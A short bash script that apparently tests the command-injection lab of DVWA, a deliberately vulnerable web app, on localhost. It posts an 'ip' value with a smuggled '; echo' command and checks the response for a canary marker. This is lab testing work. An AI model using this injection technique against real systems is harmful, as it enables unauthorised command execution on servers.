#!/usr/bin/env bash
set -euo pipefail
BASE="${BASE:-http://127.0.0.1:8081}"
: "${DVWA_COOKIE:?set DVWA_COOKIE to the authenticated DVWA cookie}"
MARKER="RTCMDCANARY"
curl -sS -X POST "$BASE/vulnerabilities/exec/" \
  -H "Cookie: $DVWA_COOKIE" \
  --data-urlencode "ip=127.0.0.1; echo $MARKER" \
  --data "Submit=Submit" | tee "$(dirname "$0")/response.txt"
grep -q "$MARKER" "$(dirname "$0")/response.txt"
